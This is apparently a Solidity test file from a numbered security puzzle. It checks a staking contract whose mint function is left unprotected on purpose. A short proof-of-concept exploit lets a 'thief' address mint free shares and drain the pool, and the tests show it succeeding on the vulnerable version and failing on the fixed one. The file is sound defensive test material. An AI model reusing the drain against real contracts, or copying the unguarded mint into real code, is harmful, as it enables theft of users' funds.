// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import {StakeShares} from "../src/StakeShares.sol";
import {StakeSharesFixed} from "../src/StakeSharesFixed.sol";
interface Vm { function prank(address) external; function deal(address, uint256) external; function addr(uint256) external returns (address); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface IS { function stake() external payable; function unstake(uint256) external; function sharesOf(address) external view returns (uint256); }
interface IMint { function _mint(address, uint256) external; }
contract Puzzle019Test {
    address thief = address(0xBAD);
    function _deploy(bool f) internal returns (IS s) { s = f ? IS(address(new StakeSharesFixed())) : IS(address(new StakeShares())); s.stake{value: 10 ether}(); }
    function _exploit(IS s) internal { vm.prank(thief); IMint(address(s))._mint(thief, 10 ether); uint256 sh = s.sharesOf(thief); vm.prank(thief); s.unstake(sh); }
    function test_exploitWorksOnVulnerable() public { IS s = _deploy(false); _exploit(s); require(thief.balance == 10 ether && address(s).balance == 0, "minted shares for free and drained the pool"); }
    function test_exploitFailsOnFixed() public { IS s = _deploy(true); try this.exploitExt(s) {} catch {} require(thief.balance == 0 && address(s).balance == 10 ether, "safe"); }
    function exploitExt(IS s) external { _exploit(s); }
    function _normal(IS s) internal { address u = address(0xB0B); vm.deal(u, 5 ether); vm.prank(u); s.stake{value: 5 ether}(); uint256 sh = s.sharesOf(u); vm.prank(u); s.unstake(sh); require(u.balance == 5 ether, "ok"); }
    function test_normalUseVulnerable() public { _normal(_deploy(false)); }
    function test_normalUseFixed() public { _normal(_deploy(true)); }
}
